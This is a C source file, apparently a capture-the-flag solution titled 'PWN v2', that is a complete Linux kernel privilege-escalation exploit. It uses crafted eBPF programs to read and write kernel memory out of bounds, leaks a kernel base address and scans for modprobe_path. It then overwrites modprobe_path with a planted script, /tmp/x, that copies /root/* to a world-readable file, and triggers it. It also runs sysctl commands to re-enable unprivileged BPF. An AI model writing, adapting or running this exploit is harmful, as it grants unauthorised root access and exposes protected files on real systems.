#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>
#include <errno.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

int main() {
    setbuf(stdout, NULL);
    puts("=== PWN v2 ===");

    // Step 1: Enable unprivileged BPF via setuid sysctl
    puts("[*] Enabling unprivileged BPF...");
    int ret = system("sysctl -w kernel.unprivileged_bpf_disabled=0");
    printf("[*] sysctl returned %d\n", ret);

    // Also try to enable JIT
    system("sysctl -w net.core.bpf_jit_enable=1 2>/dev/null");

    // Step 2: Create BPF map
    mfd = map_c();
    if (mfd < 0) {
        printf("[-] map fail: %s\n", strerror(errno));
        return 1;
    }
    printf("[+] map fd = %d\n", mfd);

    // Step 3: Test OOB read
    puts("[*] Testing OOB read...");
    uint64_t t = arb_read(0);
    printf("[*] read(0) = 0x%lx\n", t);
    if (t == 0) {
        puts("[-] OOB read failed, checking verifier...");
        return 1;
    }

    // Setup modprobe payload
    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/p");
    system("chmod +x /tmp/p");

    // Find kernel pointer
    puts("[*] Looking for kernel pointers...");
    uint64_t kptr = 0;
    for (int64_t off = -0x200; off < 0; off += 8) {
        uint64_t v = arb_read(off);
        if ((v >> 32) == 0xffffffff && ((v >> 24) & 0xff) >= 0x80) {
            printf("[*] kptr @%ld = 0x%lx\n", off, v);
            if (!kptr) kptr = v;
        }
    }
    if (!kptr) { puts("[-] no kptr"); return 1; }

    uint64_t kbase = kptr & ~0x1fffffULL;
    printf("[+] kbase = 0x%lx\n", kbase);
    printf("[*] modprobe_path should be at 0x%lx\n", kbase + 0x10be1e0);

    // Search for modprobe_path - scan full 128MB
    puts("[*] Searching for /sbin/modprobe...");
    int found = 0;

    // Try negative first (kernel usually loaded before heap)
    for (int64_t off = -0x1000 + 0x1e0; off >= -0x8000000 && !found; off -= 0x1000) {
        uint64_t v = arb_read(off);
        char *c = (char*)&v;
        if (c[0]=='/' && c[1]=='s' && c[2]=='b' && c[3]=='i' && c[4]=='n') {
            printf("[+] FOUND @%ld = %.8s\n", off, c);
            arb_write(off, 0x782f706d742fULL);  // "/tmp/x\0"
            puts("[*] Triggering modprobe...");
            system("/tmp/p 2>/dev/null");
            usleep(500000);
            puts("[*] Reading flag...");
            system("cat /tmp/f");
            system("cat /root/* 2>/dev/null");
            found = 1;
        }
        if (((-off) & 0x3fffff) == 0x1e0) printf("[*] -%ldMB\n", (-off)/0x100000);
    }

    if (!found) {
        puts("[*] Trying positive offsets...");
        for (int64_t off = 0x1000 + 0x1e0; off <= 0x8000000 && !found; off += 0x1000) {
            uint64_t v = arb_read(off);
            char *c = (char*)&v;
            if (c[0]=='/' && c[1]=='s' && c[2]=='b' && c[3]=='i' && c[4]=='n') {
                printf("[+] FOUND @%ld = %.8s\n", off, c);
                arb_write(off, 0x782f706d742fULL);
                system("/tmp/p 2>/dev/null");
                usleep(500000);
                system("cat /tmp/f");
                found = 1;
            }
            if ((off & 0x3fffff) == 0x1e0) printf("[*] +%ldMB\n", off/0x100000);
        }
    }

    puts("[*] Done");
    system("cat /tmp/f 2>/dev/null");
    return 0;
}
